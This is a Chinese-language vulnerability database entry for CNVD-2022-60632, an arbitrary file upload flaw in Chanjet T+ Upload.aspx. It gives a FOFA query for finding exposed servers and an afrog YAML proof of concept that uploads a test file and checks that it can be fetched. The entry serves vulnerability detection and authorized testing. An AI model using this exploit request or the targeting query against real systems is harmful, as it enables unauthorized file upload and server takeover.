---
title: 'CNVD-2022-60632: 畅捷通T+ SetupAccount 任意文件上传'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: 畅捷通T+ SetupAccount
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2022/CNVD-2022-60632.yaml
biupoc_url: https://poc.biu.life/ti/ySCCHUKMGAemaY09332GRmfnynEDdLrVro1N-Zrj-yXmTHwFKUif7GYxQ9vp89MYxAZkg9g1Z1SkYuOVxma1ojW98uv-Ejr825cuMQK6VaNsRJlOvGBg
references:
- https://github.com/izj007/wechat/blob/main/articles/%5BZ2O%E5%AE%89%E5%85%A8%E6%94%BB%E9%98%B2%5D-2022-9-23-CNVD-2022-60632%20%E7%95%85%E6%8D%B7%E9%80%9A%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0.md
- https://zhuanlan.zhihu.com/p/622179945
- https://www.cnblogs.com/mr-ryan/p/17769602.html
- https://whoopscs.com/posts/cnvd-2022-60632/
- https://github.com/hughink/CNVD-2022-60632
- https://www.o2oxy.cn/4104.html
- https://stack.chaitin.com/vuldb/detail/157cc620-700c-47f7-9aa8-c3590a6cca04
- https://avd.aliyun.com/detail?id=AVD-2022-1443901
- https://nic.seu.edu.cn/info/1047/1357.htm
- https://peiqi.wgpsec.org/wiki/webapp/%E7%94%A8%E5%8F%8B/%E7%94%A8%E5%8F%8B%20%E7%95%85%E6%8D%B7%E9%80%9AT+%20Upload.aspx%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.html
---

# CNVD-2022-60632: 畅捷通T+ SetupAccount 任意文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ySCCHUKMGAemaY09332GRmfnynEDdLrVro1N-Zrj-yXmTHwFKUif7GYxQ9vp89MYxAZkg9g1Z1SkYuOVxma1ojW98uv-Ejr825cuMQK6VaNsRJlOvGBg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：畅捷通T+ SetupAccount
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

畅捷通T+ Upload.aspx处存在任意文件上传漏洞，攻击者可以从其中获取服务器权限。fofa: app="畅捷通-TPlus" && icon_hash="-2067519629"

## PoC

```yaml
id: CNVD-2022-60632

info:
  name: 畅捷通T+ SetupAccount 任意文件上传
  author: zan8in
  severity: critical
  verified: true
  description: |
    畅捷通T+ Upload.aspx处存在任意文件上传漏洞，攻击者可以从其中获取服务器权限。
    fofa: app="畅捷通-TPlus" && icon_hash="-2067519629"
  tags: cnvd,cnvd2022,chanjet,fileupload
  created: 2024/12/30

set:
  randstr: randomLowercase(20)
  randbody: randomLowercase(32)
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /tplus/SM/SetupAccount/Upload.aspx?preload=1
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: |
        ------WebKitFormBoundary{{rboundary}}
        Content-Disposition: form-data; name="File1";filename="{{randstr}}.html"
        Content-Type: image/jpeg

        {{randbody}}
        ------WebKitFormBoundary{{rboundary}}--
    expression: response.status == 200
  r1:
    request:
      method: GET
      path: /tplus/SM/SetupAccount/images/{{randstr}}.html
    expression: response.status == 200 && response.body.bcontains(bytes(randbody))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_cnvd-2022-60632-畅捷通t-setupaccount-任意文件上传.yaml`](../../pocs/2025/2025_cnvd-2022-60632-畅捷通t-setupaccount-任意文件上传.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2022/CNVD-2022-60632.yaml
- https://github.com/izj007/wechat/blob/main/articles/%5BZ2O%E5%AE%89%E5%85%A8%E6%94%BB%E9%98%B2%5D-2022-9-23-CNVD-2022-60632%20%E7%95%85%E6%8D%B7%E9%80%9A%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0.md
- https://zhuanlan.zhihu.com/p/622179945
- https://www.cnblogs.com/mr-ryan/p/17769602.html
- https://whoopscs.com/posts/cnvd-2022-60632/
- https://github.com/hughink/CNVD-2022-60632
- https://www.o2oxy.cn/4104.html
- https://stack.chaitin.com/vuldb/detail/157cc620-700c-47f7-9aa8-c3590a6cca04
- https://avd.aliyun.com/detail?id=AVD-2022-1443901
- https://nic.seu.edu.cn/info/1047/1357.htm
- https://peiqi.wgpsec.org/wiki/webapp/%E7%94%A8%E5%8F%8B/%E7%94%A8%E5%8F%8B%20%E7%95%85%E6%8D%B7%E9%80%9AT+%20Upload.aspx%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.html
